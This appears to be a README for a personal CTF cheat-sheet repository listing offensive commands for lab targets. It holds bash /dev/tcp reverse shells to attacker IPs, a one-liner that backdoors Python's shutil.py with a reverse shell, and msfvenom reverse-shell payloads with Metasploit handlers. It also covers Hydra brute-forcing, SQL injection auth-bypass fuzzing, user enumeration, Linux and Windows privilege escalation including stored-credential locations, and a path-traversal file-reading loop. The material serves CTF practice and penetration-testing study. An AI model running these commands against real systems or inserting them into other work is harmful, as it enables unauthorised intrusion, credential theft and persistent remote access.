# CTF-Cheatsheet

This repository shall collect a various collection of commands and other useful tricks used during a CTF challenge.  

# Quicklinks
Here will be some links to either external or files inside this Repo that have been useful in the past.
- Useful Wordlists and other Payloads: [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/)
- [ReverseShellGenerator](https://www.revshells.com/)
- Executables that can be used to bypass local security restrictions: [GTFOBins](https://gtfobins.org/)
- [Hash Identifier](https://gitlab.com/kalilinux/packages/hash-identifier/-/raw/kali/master/hash-id.py)


# Reconnaissance
## Portscans
First step is *always* to do proper reconnaisance.  
For that proper port-scanning is recommended.

```bash
# Regular portscan, works for most use-cases
nmap -sS -sV -A -O -Pn <target>

# Scanning all the TCP ports available on the system
nmap -p- <target>

# Does further FTP enumeration using NMAP scripts
nmap -p 21 <target> --script ftp-anon

```

## Web Content Discovery
Searching for several directories available on a webserver.

```bash
# Regular command to use
gobuster dir -u http://<target> -w <wordlist>

# Example command referring to THM attack-box configuration
gobuster dir -u http://10.10.10.1 -w /usr/share/wordlists/SecLists/Discovery/Web-Content/directory-list-2.3-small.txt

# Also remember to search not only directories, but files inside directories, that have been discovered already!
gobuster dir -u http://<target>/<discovered-directory> -w <wordlist> -x <file-extionsions-to-look-for>

# Another Example
gobuster dir -u http://10.10.10.1/scripts -w /usr/share/wordlists/SecLists/Discovery/Web-Content/directory-list-2.3-small.txt -x txt,php,conf,bk,log
```

## Web Vulnerability Scan
Low-hanging fruits can be discovered this way, also sometimes finds interesting directories!

```bash
nikto -h http://<target>
```

## Subdomain Enumeration
```bash
# General Syntax
ffuf -w <wordlist> -u http://<targetDomain>/ -H "Host:FUZZ.<targetDomain>" -fw 6

# Example
ffuf -w /usr/share/wordlists/SecLists/Discovery/DNS/subdomains-top1million-110000.txt -u http://<targetDomain>/ -H "Host:FUZZ.<targetDomain>" -fw 6
```

## Username FuZZing
It might be possible to enumerate existing users.  
For example if there is a signup page that gives immediate response if a user already exists upon entering a username, you can abuse that feature to enumerate available users.
```bash
# General Syntax
ffuf -w <wordllist> -X POST -d "<parametersOfPOST>" -H "Content-Type: application/x-www-form-urlencoded" -u http://<target>/customers/signup -mr "<StringInResponseToLookFor"

# Example
ffuf -w /usr/share/wfuzz/wordlist/others/names.txt -X POST -d "username=FUZZ&email=x&password=x&cpassword=x" -H "Content-Type: application/x-www-form-urlencoded" -u http://10.10.7.151/customers/signup -mr "username already exists"
```

## Detection of SQLi
In many CTFs a SQL injection is possible at some point. Detecting it can be hard, but I have found a few things that helped me.  
Inside the "[PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/)" Repository quite a few helpful lists are available, that can be used in combination with Burp for example.  
One of the most useful files is located in [Resources/AuthBypass.txt](./Resources/AuthBypass.txt).  
Usage:
1. Open Burp and capture a request where the fields are filled which should be tested for injection.
2. Send to Intruder
3. Mark the field content (e.g.: <url>?user=admin becomes: <url>?user=admin§§)
4. Load a desired wordlist (e.g. the one linked in this Repo)
5. Don't forget Character Encoding, I usually do "Encode all Characters"
6. ATTACK

# Weaponization
## Web-Shells
When Execution of payload is possible inside the WebApp, a Web-Shell might be the next step.  
An example file can be found [here](./Payloads/php-web-shell.php) (needs to be edited).

## Reverse Shells
A short overview of the most common and used reverse shells.  
More can be found (generated) using [this tool](https://www.revshells.com/).

```bash
# Reverse Shell called from bash Script (e.g. after cron execution)
bash -i >& /dev/tcp/10.8.158.62/6666 0>&1

# Python
echo "import os;os.system(\"bash -c 'bash -i >& /dev/tcp/10.9.2.12/4444 0>&1'\")" > /usr/lib/python3.8/shutil.py

# Upgrade a reverse Shell
python -c 'import pty; pty.spawn("/bin/bash")'

```

## Stabilizing Reverse Shells
```bash
# Technique 1: Python
python3 -c 'import pty;pty.spawn("/bin/bash")'
export TERM=xterm
ctrl + z (Shell in Background schicken ) danach: stty raw -echo; fg
# Revert
reset

# Technique 2: rlwrap
rlwrap nc -vnlp <port>
ctrl + z #(send Shell to Background) then: 
stty raw -echo; fg

# Technique 3: socat
# Adjust Screen Size:
stty -a # -> note rows and columns (own Shell)
stty rows <number> #(in reverse shell)
stty cols <number> #(in reverse shell)

```


# Delivery
## Local Python Web-Server
During the test, when already access has been established to the target and files need to be exchanged, I highly recommend using the local python WebServer.  
The target can then access the local directory of the attacker machine and download files.

```bash
# Attacker Machine
sudo python3 -m http.server 8080

# Target machine
wget http://<attackerIP>:8080/<desiredFilename>
```

# Exploitation
## Brute Force 
### Hydra on basic auth
```bash
# General Syntax
hydra -I -V -l <userName> -P <wordlist> "http-get://<target>/protected:A=BASIC:F=401"
hydra -I -l <userName> -P <wordlist> -s 80 -f -V <target> http-get <targetDirectory>

# Examples
hydra -I -V -l bob -P /usr/share/wordlists/rockyou.txt "http-get://10.10.94.75/protected:A=BASIC:F=401"
hydra -I -l admin -P /usr/share/wordlists/SecLists/Passwords/Common-Credentials/500-worst-passwords.txt -s 80 -f -V enum.thm http-get /labs/basic_auth
```

## Privilege Escalation
### Linux
#### LinPEAS
LinPEAS does a lot of the things, that are described in the chapter "Linux" but fully automated.  
Inside the THM Attack Box the LinPEAS Script is already downloaded (/root/Desktop/Tools/PEAS/linPEAS) and can be copied to the target machine (refer to [Delivery](#delivery) chapter).  
Before execution, make sure to adjust the terminal settings (Edit -> Profile Preferences... -> Scrolling -> tick the "Unlimited" box).

#### sbit
Search for executables that have the sbit set, so higher privileges can be achieved during execution.

```bash
find / -type f -perm -04000 -ls 2>/dev/null
```
Compare the executables found with [this](https://gtfobins.org/) website.

#### capabilities
Same as sbit, just with capabilities.

```bash
getcap -r / 2>/dev/null
```

#### Writable Locations
```bash
find / -writable 2>/dev/null | cut -d "/" -f 2,3 | grep -v proc | sort -u
```


### Windows
#### Locations of stored Passwords
- C:\Unattend.xml
- C:\Windows\Panther\Unattend.xml
- C:\Windows\Panther\Unattend\Unattend.xml
- C:\Windows\system32\sysprep.inf
- C:\Windows\system32\sysprep\sysprep.xml

```pwsh
# PowerShell History
type %userprofile%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt

# Stored Credentials
cmdkey /list
runas /savecred /user:admin cmd.exe

# Proxy Passwords inside PuTTY
reg query HKEY_CURRENT_USER\Software\SimonTatham\PuTTY\Sessions\ /f "Proxy" /s
```

IIS Configuration File locations:
- C:\inetpub\wwwroot\web.config
- C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\web.config

#### Scheduled Tasks
```pwsh
# Show scheduled tasks
schtasks

# Check permissions of a file
icacls <filename>
```

#### AlwaysElevatedInstall
```pwsh
# First Check:
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer
reg query HKLM\\SOFTWARE\\Policies\\Microsoft\Windows\Installer
```
If both are set, create a msfvenom file (filetype .msi) which can be executed with elevated privileges.

#### Priv2Admin
Refer to [Priv2Admin](./Resources/Priv2Admin.md).

#### WinPEAS
The usage is similar to LinPEAS (see [above](#linpeas)).
The files for windows are also located in the same place.  


#### WES-NG (Windows Exploit Suggester - Next Generation)
Refer to [wesng](https://github.com/bitsadmin/wesng)

# Installation


# Command & Control
## Metasploit
Metasploit can be used for several Vulnerability exploits. Since it fits to every chapter I added it here.  

```bash
# Create Meterpreter Reverse Shell Payload
# Linux
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=<attackerIP> LPORT=<ListeningPort> -f elf > filename.exe

# Windwos
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<attackerIP> LPORT=<ListeningPort> -f exe > filename.exe

# PHP
msfvenom -p php/meterpreter_reverse_tcp LHOST=<attackerIP> LPORT=<ListeningPort> -f raw > rev_shell.php

# ASP
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<attackerIP> LPORT=<ListeningPort> -f asp > rev_shell.asp

# Python
msfvenom -p cmd/unix/reverse_python LHOST=<attackerIP> LPORT=<ListeningPort> -f raw > rev_shell.py

# Catch Reverse Shell
msfconsole
use exploit/multi/handler
# Linux
set payload linux/x64/meterpreter/reverse_tcp
# Windows
set payload windows/meterpreter/reverse_tcp

set LHOST=<attackerIP>
set LPORT=<ListeningPort>

exploit

# Send Session to background
bg

# Use Metasploit Exploit suggester to search for vulnerabilites that can be exploited by Metasploit
use post/multi/recon/local_exploit_suggester
set SESSION <sessionID>
exploit

```


# Misc
## List Creation
You can create wordlists on-the-fly using crunch.  
This can be particular useful when searching for custom file-extensions for example.

```bash
# Creates a wordlist containing characters from a to z (no capital letters) with a length from 1 to 3
crunch 1 3 abcdefghijklmnopqrstuvwxyz > wordlist.txt

# Creates a wordlist containing characters from a to z (including capital letters) with a length from 1 to 3
crunch 1 3 abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ > wordlist.txt

# Creates a wordlist containing characters from a to z (including capital letters) and numbers with a length from 1 to 3
crunch 1 3 abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789 > wordlist.txt
```

## FFuF Testing of Existence
Use-Case: I was searching for a file on a webserver. I knew the name, but not the extension that was chosen by the User.  
So I came up with the following:
1. Creating a wordlist with extensions (see crunch above)
2. Feeding the data in FFuF

```bash
# The filename is "script" and the "FUZZ" part will be tested from the wordlist. -fc 404 means that this response code will be ignored.
ffuf -u http://<target>/scripts/script.FUZZ -w extensions.txt -fc 404
```

## Generate a shadow Password with openssl
```bash
# Creates an entry inside the Shadow file for user root with password 1234
openssl passwd -1 -salt root 1234
```

## NMAP Alternative
If you find yourself ever in the situation that NMAP is not available, thats the way to go (only works on Linux).
```bash
# Searches for available Hosts
for i in {1..255}; do (ping -c 1 192.168.1.${i} | grep "bytes from" &); done

# Enumerates available TCP Ports on given Host
for i in {1..65535}; do (echo > /dev/tcp/192.168.1.1/$i) >/dev/null 2>&1 && echo $i is open; done
```

## Check Webserver FileReadability through Path Traversal
I had the situation, that I was able to access the filesystem through a vulnerability in PHP.  
This script takes an input file (combine with [UsefulLinuxFiles.txt](./Resources/UsefulLinuxFiles.txt)) and runs it againgst the vulnerable endpoint, and prints the content of the file, if accessible.

```bash
while IFS="" read -r p || [ -n "$p" ]
do
  printf '%s\n' "$p"
  curl 'http://dev.team.thm/script.php?page='"$p"
done < UsefulLinuxFiles.txt
```